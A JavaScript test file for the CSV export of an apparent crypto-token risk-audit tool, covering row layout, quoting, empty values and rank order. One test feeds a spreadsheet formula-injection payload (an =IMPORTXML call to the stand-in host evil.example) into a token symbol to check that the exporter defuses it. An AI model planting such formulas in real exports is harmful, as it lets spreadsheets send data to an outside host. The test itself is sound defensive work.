import { test } from "node:test";
import assert from "node:assert/strict";
import { buildCsv, CSV_HEADER } from "../src/csv.js";

const header = CSV_HEADER.join(",");

test("csv row carries ranked token figures and authority state", () => {
  const csv = buildCsv({
    tokens: [
      {
        mint: "MintAAA",
        symbol: "AAA",
        name: "Alpha",
        score: 82.5,
        band: "Severe",
        coveragePercent: 100,
        valueUsd: 12.5,
        priceUsd: 0.25,
        change24hPercent: -4.5,
        volume24hUsd: 90000,
        marketCapUsd: 2500000,
        reserveUsd: 180000,
        uiAmount: 50,
        holderCount: 120,
        top10Percent: 61.5,
        concentration: { largestPercent: 30, top3Percent: 48, top10Hhi: 1450 },
        holderCliff: { top10ValueUsd: 1537500, reserveMultiple: 8.54, band: "high" },
        gtScore: 40,
        chain: { mintAuthority: "Auth111", freezeAuthority: null },
        flags: ["Mint authority active", "Top 10 holders hold over half"],
      },
    ],
  });
  assert.equal(
    csv,
    header +
      "\n1,MintAAA,AAA,Alpha,82.5,Severe,100,12.5,0.25,-4.5,90000,2500000,180000,50,120,61.5,30,48,1450,1537500,8.54,high,40,active,revoked,Mint authority active; Top 10 holders hold over half\n",
  );
});

test("csv guards spreadsheet formula injection in source metadata", () => {
  const csv = buildCsv({
    tokens: [
      {
        mint: "MintBBB",
        symbol: '=IMPORTXML("http://evil.example","//x")',
        name: "@evil",
        score: null,
        band: "Not scored",
        coveragePercent: 20,
        chain: null,
        flags: ["+2+2"],
      },
    ],
  });
  const row = csv.split("\n")[1];
  assert.ok(row.includes(`"'=IMPORTXML(""http://evil.example"",""//x"")"`));
  assert.ok(row.includes(",'@evil,"));
  assert.ok(row.endsWith(",'+2+2"));
  assert.ok(row.includes(",unknown,unknown,"));
});

test("csv quotes commas, quotes, and newlines in names", () => {
  const csv = buildCsv({
    tokens: [
      {
        mint: "MintCCC",
        symbol: "CCC",
        name: 'Token, "Inc"\nLine',
        score: 10,
        band: "Lower",
        coveragePercent: 80,
        chain: { mintAuthority: null, freezeAuthority: null },
        flags: [],
      },
    ],
  });
  assert.ok(csv.includes('"Token, ""Inc""\nLine"'));
});

test("csv with no tokens is header only and nulls stay empty", () => {
  assert.equal(buildCsv({ tokens: [] }), header + "\n");
  const csv = buildCsv({
    tokens: [{ mint: "MintDDD", symbol: null, name: null, score: null, band: "Not scored", coveragePercent: 0, flags: [] }],
  });
  assert.equal(csv.split("\n")[1], "1,MintDDD,,,,Not scored,0,,,,,,,,,,,,,,,,,unknown,unknown,");
});

test("csv keeps audit rank order and negative figures untouched", () => {
  const csv = buildCsv({
    tokens: [
      { mint: "MintHigh", symbol: "HIGH", name: "High", score: 90, band: "Severe", coveragePercent: 100, valueUsd: -1.5, flags: [] },
      { mint: "MintLow", symbol: "LOW", name: "Low", score: 5, band: "Lower", coveragePercent: 100, flags: [] },
    ],
  });
  const lines = csv.trimEnd().split("\n");
  assert.ok(lines[1].startsWith("1,MintHigh,"));
  assert.ok(lines[1].includes(",-1.5,"));
  assert.ok(lines[2].startsWith("2,MintLow,"));
});
